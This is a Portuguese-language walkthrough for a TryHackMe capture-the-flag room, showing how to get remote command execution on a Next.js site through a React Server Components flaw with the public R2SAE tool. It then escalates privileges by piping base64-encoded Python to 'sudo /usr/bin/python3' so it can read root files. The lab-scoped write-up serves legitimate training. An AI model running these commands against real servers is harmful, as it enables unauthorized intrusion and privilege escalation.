# Corp Website

Na sala [Corp Website](https://tryhackme.com/room/lafb2026e7), o site Romance & Co usa Next.js. A aplicação da instância aceita a exploração de React Server Components conhecida como React2Shell, que permite executar comandos no servidor. O processo roda como `daniel`; essa conta pode executar o Python do sistema via `sudo`, o que permite ler a segunda flag.

Use uma Kali conectada à VPN do TryHackMe ou a AttackBox. Inicie a **Lab Machine** e substitua o IP da sua instância:

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -I "http://$TARGET:3000/"
```

Na resposta, `X-Powered-By: Next.js` confirma o framework. A página de contato é predominantemente visual; não é necessário preencher seu formulário para alcançar as flags.

## 1. Confirmar a execução remota

Usamos a ferramenta pública [R2SAE, de sammwyy](https://github.com/sammwyy/R2SAE), para testar a falha de React Server Actions. Na Kali, verifique se o módulo Python `requests` está instalado; se faltar, instale o pacote `python3-requests` pelo APT. Faça o teste somente contra a VM da sala:

```bash
git clone https://github.com/sammwyy/R2SAE.git /tmp/r2sae
python3 -c 'import requests'

python3 /tmp/r2sae/r2sae.py --no-banner scan \
  "http://$TARGET:3000" --active
```

O teste ativo deve apontar a execução de `id` como o usuário `daniel`. Agora consulte o diretório dele e leia o arquivo identificado:

```bash
python3 /tmp/r2sae/r2sae.py --no-banner exec \
  "http://$TARGET:3000" -c 'ls /home/daniel'

python3 /tmp/r2sae/r2sae.py --no-banner exec \
  "http://$TARGET:3000" -c 'cat /home/daniel/user.txt'
```

Envie o valor lido como primeira resposta da sala.

## 2. Testar a permissão elevada e ler a flag root

No laboratório, `daniel` consegue executar `/usr/bin/python3` com `sudo`. A ferramenta R2SAE insere o comando em uma cadeia JavaScript delimitada por aspas simples; usar outra aspa simples dentro do comando pode quebrar o payload. Para manter o código Python sem aspas no comando transmitido, codifique-o em Base64 e faça o Python ler o script pela entrada padrão.

Primeiro, faça um teste sem ler arquivos:

```bash
TEST_CODE=$(printf 'print(123)' | base64 -w0)
python3 /tmp/r2sae/r2sae.py --no-banner exec \
  "http://$TARGET:3000" \
  -c "echo $TEST_CODE|base64 -d|sudo /usr/bin/python3"
```

O retorno `123` confirma que o Python elevado executou. Leia então o arquivo root:

```bash
ROOT_CODE=$(printf 'print(open("/root/root.txt").read())' | base64 -w0)
python3 /tmp/r2sae/r2sae.py --no-banner exec \
  "http://$TARGET:3000" \
  -c "echo $ROOT_CODE|base64 -d|sudo /usr/bin/python3"
```

Envie o valor retornado no segundo campo da sala.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | Pendente |
| 1 | 2 | What is the root flag? | Pendente |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
